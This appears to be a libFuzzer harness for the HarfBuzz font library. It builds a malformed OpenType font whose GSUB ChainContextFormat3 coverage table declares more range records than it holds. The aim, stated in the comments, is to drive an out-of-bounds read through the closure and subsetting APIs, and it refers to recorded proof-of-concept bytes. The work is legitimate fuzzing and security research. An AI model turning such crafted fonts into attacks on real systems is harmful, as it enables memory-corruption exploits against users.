#include "hb-fuzzer.hh"

#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <assert.h>

#include "hb-subset.h"

#include <cstdint>
#include <cstddef>
#include <vector>

/*
 * H5: ChainContextFormat3::closure sibling path.
 *
 * We build a minimal sfnt containing a GSUB table whose single lookup is
 * type 6 (ChainContext) format 3. The ChainContextFormat3 subtable references
 * backtrack/input/lookahead Coverage tables; we point one of them at a
 * CoverageFormat2 whose rangeRecord count and first/last fields are carved
 * from the fuzz bytes. The subset / substitute-closure paths then walk
 * chain_context_closure_lookup -> context_closure_recurse_lookups ->
 * intersected_coverage_glyphs -> RangeRecord::intersects, reading first/last
 * BEInt fields at an offset computed from the attacker-controlled count.
 *
 * We drive the real public API (hb_ot_layout_lookups_substitute_closure and
 * hb_subset) over the constructed face.
 */

static void be16 (std::vector<uint8_t> &v, unsigned off, uint16_t x)
{
  v[off]   = (uint8_t) (x >> 8);
  v[off+1] = (uint8_t) (x & 0xff);
}

static void push16 (std::vector<uint8_t> &v, uint16_t x)
{
  v.push_back ((uint8_t) (x >> 8));
  v.push_back ((uint8_t) (x & 0xff));
}

static void push32 (std::vector<uint8_t> &v, uint32_t x)
{
  v.push_back ((uint8_t) (x >> 24));
  v.push_back ((uint8_t) (x >> 16));
  v.push_back ((uint8_t) (x >> 8));
  v.push_back ((uint8_t) (x & 0xff));
}

/* Build a GSUB table with a ChainContextFormat3 lookup pointing at a
 * CoverageFormat2 whose len/first/last are fuzzer-controlled. */
static std::vector<uint8_t>
build_gsub (uint16_t cov_count, uint16_t rr_first, uint16_t rr_last,
            uint16_t lookupCount, uint16_t seqIndex, uint16_t lookupListIndex)
{
  std::vector<uint8_t> g;

  /* GSUB header: version 1.0, offsets to ScriptList, FeatureList, LookupList */
  push32 (g, 0x00010000);          // version
  push16 (g, 10);                  // ScriptList offset (placeholder, minimal)
  push16 (g, 0);                   // FeatureList offset (set below)
  push16 (g, 0);                   // LookupList offset (set below)

  /* ScriptList at offset 10: 0 scripts */
  unsigned scriptListOff = g.size (); // should be 10
  push16 (g, 0);                   // scriptCount = 0

  /* FeatureList */
  unsigned featureListOff = g.size ();
  push16 (g, 0);                   // featureCount = 0

  be16 (g, 6, (uint16_t) featureListOff);

  /* LookupList */
  unsigned lookupListOff = g.size ();
  be16 (g, 8, (uint16_t) lookupListOff);
  push16 (g, 1);                   // lookupCount = 1
  unsigned lookupOffPos = g.size ();
  push16 (g, 0);                   // offset to Lookup[0], fill later

  /* Lookup[0] */
  unsigned lookupOff = g.size ();
  be16 (g, lookupOffPos, (uint16_t) (lookupOff - lookupListOff));
  push16 (g, 6);                   // lookupType = 6 (ChainContext)
  push16 (g, 0);                   // lookupFlag
  push16 (g, 1);                   // subTableCount = 1
  unsigned subOffPos = g.size ();
  push16 (g, 0);                   // offset to subtable[0], fill later

  /* ChainContextFormat3 subtable */
  unsigned subOff = g.size ();
  be16 (g, subOffPos, (uint16_t) (subOff - lookupOff));
  push16 (g, 3);                   // format = 3
  /* backtrackGlyphCount = 1, one coverage offset */
  push16 (g, 1);                   // backtrackGlyphCount
  unsigned backtrackCovOffPos = g.size ();
  push16 (g, 0);                   // backtrack coverage offset, fill later
  /* inputGlyphCount = 1, one coverage offset */
  push16 (g, 1);                   // inputGlyphCount
  unsigned inputCovOffPos = g.size ();
  push16 (g, 0);                   // input coverage offset, fill later
  /* lookaheadGlyphCount = 1, one coverage offset */
  push16 (g, 1);                   // lookaheadGlyphCount
  unsigned lookaheadCovOffPos = g.size ();
  push16 (g, 0);                   // lookahead coverage offset, fill later
  /* lookupCount and lookupRecords (attacker-controlled count) */
  push16 (g, lookupCount);         // seqLookupCount
  push16 (g, seqIndex);            // lookupRecord[0].sequenceIndex
  push16 (g, lookupListIndex);     // lookupRecord[0].lookupListIndex

  /* CoverageFormat2 table, referenced by all three coverage offsets. */
  unsigned covOff = g.size ();
  be16 (g, backtrackCovOffPos, (uint16_t) (covOff - subOff));
  be16 (g, inputCovOffPos,     (uint16_t) (covOff - subOff));
  be16 (g, lookaheadCovOffPos, (uint16_t) (covOff - subOff));
  push16 (g, 2);                   // coverageFormat = 2
  push16 (g, cov_count);           // rangeCount (attacker-controlled)
  /* Emit exactly ONE RangeRecord; the declared count may exceed this,
   * so RangeRecord::intersects reads past the allocated bytes. */
  push16 (g, rr_first);            // rangeRecord[0].first
  push16 (g, rr_last);             // rangeRecord[0].last
  push16 (g, 0);                   // rangeRecord[0].startCoverageIndex

  return g;
}

/* Build a complete sfnt wrapping the GSUB blob plus minimal supporting tables. */
static std::vector<uint8_t>
build_sfnt (const std::vector<uint8_t> &gsub)
{
  /* Minimal maxp so num_glyphs is defined. */
  std::vector<uint8_t> maxp;
  push32 (maxp, 0x00005000);       // version 0.5
  push16 (maxp, 16);               // numGlyphs

  /* Minimal head (just enough bytes). */
  std::vector<uint8_t> head (54, 0);
  /* magicNumber at offset 12 */
  head[12] = 0x5F; head[13] = 0x0F; head[14] = 0x3C; head[15] = 0xF5;

  struct Table { char tag[5]; const std::vector<uint8_t> *data; };
  std::vector<Table> tables;
  tables.push_back (Table{"GSUB", &gsub});
  tables.push_back (Table{"maxp", &maxp});
  tables.push_back (Table{"head", &head});

  unsigned numTables = (unsigned) tables.size ();

  std::vector<uint8_t> out;
  push32 (out, 0x00010000);        // sfnt version
  push16 (out, (uint16_t) numTables);
  /* searchRange, entrySelector, rangeShift (not validated strictly) */
  push16 (out, 16);
  push16 (out, 0);
  push16 (out, 0);

  unsigned dirStart = out.size ();
  unsigned recordSize = 16;
  unsigned dataStart = dirStart + recordSize * numTables;
  /* pad dataStart to 4 */
  dataStart = (dataStart + 3) & ~3u;

  /* Reserve directory space. */
  for (unsigned i = 0; i < recordSize * numTables; i++)
    out.push_back (0);
  while (out.size () < dataStart)
    out.push_back (0);

  unsigned offset = out.size ();
  for (unsigned i = 0; i < numTables; i++)
  {
    const std::vector<uint8_t> &d = *tables[i].data;
    unsigned len = (unsigned) d.size ();
    unsigned rec = dirStart + i * recordSize;
    /* tag */
    out[rec+0] = (uint8_t) tables[i].tag[0];
    out[rec+1] = (uint8_t) tables[i].tag[1];
    out[rec+2] = (uint8_t) tables[i].tag[2];
    out[rec+3] = (uint8_t) tables[i].tag[3];
    /* checksum (0) */
    be16 (out, rec+4, 0);
    be16 (out, rec+6, 0);
    /* offset */
    out[rec+8]  = (uint8_t) (offset >> 24);
    out[rec+9]  = (uint8_t) (offset >> 16);
    out[rec+10] = (uint8_t) (offset >> 8);
    out[rec+11] = (uint8_t) (offset & 0xff);
    /* length */
    out[rec+12] = (uint8_t) (len >> 24);
    out[rec+13] = (uint8_t) (len >> 16);
    out[rec+14] = (uint8_t) (len >> 8);
    out[rec+15] = (uint8_t) (len & 0xff);

    out.insert (out.end (), d.begin (), d.end ());
    while (out.size () & 3)
      out.push_back (0);
    offset = out.size ();
  }

  return out;
}

static void
run_closure (hb_face_t *face)
{
  /* Collect lookups and drive substitute closure directly: this reaches
   * ChainContextFormat3::closure -> context_closure_recurse_lookups ->
   * intersected_coverage_glyphs -> RangeRecord::intersects. */
  hb_set_t *lookups = hb_set_create ();
  hb_ot_layout_collect_lookups (face, HB_TAG ('G','S','U','B'),
                                nullptr, nullptr, nullptr, lookups);

  hb_set_t *glyphs = hb_set_create ();
  for (hb_codepoint_t g = 0; g < 16; g++)
    hb_set_add (glyphs, g);

  hb_ot_layout_lookups_substitute_closure (face, lookups, glyphs);

  hb_set_destroy (glyphs);
  hb_set_destroy (lookups);
}

static void
run_subset (hb_face_t *face)
{
  hb_subset_input_t *input = hb_subset_input_create_or_fail ();
  if (!input) return;
  hb_subset_input_set_drop_hints (input, false);
  hb_subset_input_set_retain_gids (input, false);

  /* keep layout tables so GSUB closure runs */
  hb_set_del (hb_subset_input_drop_tables_set (input), HB_TAG ('G','S','U','B'));
  hb_set_del (hb_subset_input_drop_tables_set (input), HB_TAG ('G','P','O','S'));
  hb_set_del (hb_subset_input_drop_tables_set (input), HB_TAG ('G','D','E','F'));

  hb_set_t *glyphs = hb_subset_input_glyph_set (input);
  for (hb_codepoint_t g = 0; g < 16; g++)
    hb_set_add (glyphs, g);

  hb_face_t *result = hb_subset (face, input);
  hb_face_destroy (result);
  hb_subset_input_destroy (input);
}

extern "C" int LLVMFuzzerTestOneInput (const uint8_t *data, size_t size)
{
  alloc_state = size; /* see src/failing-alloc.c */

  if (size < 12) return 0;

  /* Carve the controlling fields explicitly; give libFuzzer the whole range. */
  uint16_t cov_count       = (uint16_t) ((data[0] << 8) | data[1]);
  uint16_t rr_first        = (uint16_t) ((data[2] << 8) | data[3]);
  uint16_t rr_last         = (uint16_t) ((data[4] << 8) | data[5]);
  uint16_t lookupCount     = (uint16_t) ((data[6] << 8) | data[7]);
  uint16_t seqIndex        = (uint16_t) ((data[8] << 8) | data[9]);
  uint16_t lookupListIndex = (uint16_t) ((data[10] << 8) | data[11]);

  std::vector<uint8_t> gsub = build_gsub (cov_count, rr_first, rr_last,
                                          lookupCount, seqIndex, lookupListIndex);
  std::vector<uint8_t> sfnt = build_sfnt (gsub);

  hb_blob_t *blob = hb_blob_create ((const char *) sfnt.data (), sfnt.size (),
                                    HB_MEMORY_MODE_READONLY, nullptr, nullptr);
  hb_face_t *face = hb_face_create (blob, 0);

  /* Route 1: direct substitute-closure over the ChainContext lookup. */
  run_closure (face);

  /* Route 2: the subset plan path, which also drives GSUB closure. */
  run_subset (face);

  hb_face_destroy (face);
  hb_blob_destroy (blob);

  /* Also feed the raw PoC bytes through the generic face/subset path so the
   * recorded PoC remains a valid seed for this harness. */
  {
    hb_blob_t *rblob = hb_blob_create ((const char *) data, size,
                                       HB_MEMORY_MODE_READONLY, nullptr, nullptr);
    hb_face_t *rface = hb_face_create (rblob, 0);
    run_closure (rface);
    hb_face_destroy (rface);
    hb_blob_destroy (rblob);
  }

  return 0;
}